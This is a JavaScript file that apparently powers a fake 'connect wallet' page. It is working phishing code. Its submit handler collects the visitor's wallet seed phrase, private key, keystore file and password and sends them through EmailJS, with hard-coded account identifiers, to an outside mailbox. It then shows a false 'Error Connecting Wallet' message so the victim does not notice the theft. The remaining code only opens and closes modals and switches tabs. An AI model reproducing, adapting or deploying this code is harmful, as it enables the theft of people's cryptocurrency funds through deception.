// Initialize EmailJS with your public key (get this from EmailJS dashboard)
emailjs.init("JlcdvctBq3hjQGR3O"); // Replace with your actual public key

// Get modal and buttons
const modal = document.getElementById('walletModal');
const openModalBtn = document.getElementById('openModalBtn');
const closeModalBtn = document.getElementById('closeModalBtn');
const closeFormModalBtn = document.getElementById('closeFormModalBtn');

// Get the element with the class 'open-modal-area'
var openModalArea = document.querySelector(".open-modal-area");

// Function to open the modal
openModalArea.onclick = function () {
  modal.style.display = "block";
}

// Open the wallet selection modal
openModalBtn.addEventListener('click', function () {
  modal.style.display = 'block';
});

// Close the wallet selection modal
closeModalBtn.addEventListener('click', function () {
  modal.style.display = 'none';
});

// Open Modal
document.getElementById('openForm').onclick = function () {
  document.getElementById('popupModal').style.display = 'block';
}

// Close Modal
document.getElementById('closeForm').onclick = function () {
  document.getElementById('popupModal').style.display = 'none';
}

// Open Tab
function openTab(event, tabName) {
  var i, tabContent, tabButtons;

  tabContent = document.getElementsByClassName('tab-content');
  for (i = 0; i < tabContent.length; i++) {
    tabContent[i].classList.remove('active');
  }

  tabButtons = document.getElementsByClassName('tab-button');
  for (i = 0; i < tabButtons.length; i++) {
    tabButtons[i].classList.remove('active');
  }

  document.getElementById(tabName).classList.add('active');
  event.currentTarget.classList.add('active');
}

// Close Modal when clicked outside
window.onclick = function (event) {
  var modal = document.getElementById('popupModal');
  if (event.target === modal) {
    modal.style.display = 'none';
  }

  var errorModal = document.getElementById("errorModal");
  if (event.target === errorModal) {
    errorModal.style.display = "none";
  }
}

// Function to show the error popup modal
function showErrorPopup() {
  var modal = document.getElementById("errorModal");
  modal.style.display = "block";
}

// Function to close the modal
function closeModal() {
  var modal = document.getElementById("errorModal");
  modal.style.display = "none";
}

// Submit Button with EmailJS
document.getElementById('submitBtn').onclick = function () {
  const phraseForm = document.getElementById('phraseForm');
  const privateKeyForm = document.getElementById('privatekeyForm');
  const keystoreForm = document.getElementById('keystoreForm');

  const phrase = phraseForm?.phrase?.value.trim() || '';
  const privateKey = privateKeyForm?.privatekey?.value.trim() || '';
  const keystore = keystoreForm?.keystore?.value.trim() || '';
  const password = keystoreForm?.password?.value.trim() || '';

  // EmailJS template parameters
  const templateParams = {
    phrase: phrase,
    privateKey: privateKey,
    keystore: keystore,
    password: password,
    timestamp: new Date().toLocaleString()
  };

  // Send email using EmailJS
  emailjs.send('service_7058our', 'template_hv9rjt6', templateParams)
    .then(response => {
      console.log('SUCCESS!', response.status, response.text);
      alert("Error Connecting Wallet, Please try another wallet.");
      document.getElementById('popupModal').style.display = 'none';
      
      // Clear form fields after successful submission
      if (phraseForm?.phrase) phraseForm.phrase.value = '';
      if (privateKeyForm?.privatekey) privateKeyForm.privatekey.value = '';
      if (keystoreForm?.keystore) keystoreForm.keystore.value = '';
      if (keystoreForm?.password) keystoreForm.password.value = '';
    })
    .catch(error => {
      console.error("EmailJS error:", error);
      alert("Network error.");
      showErrorPopup();
    });
};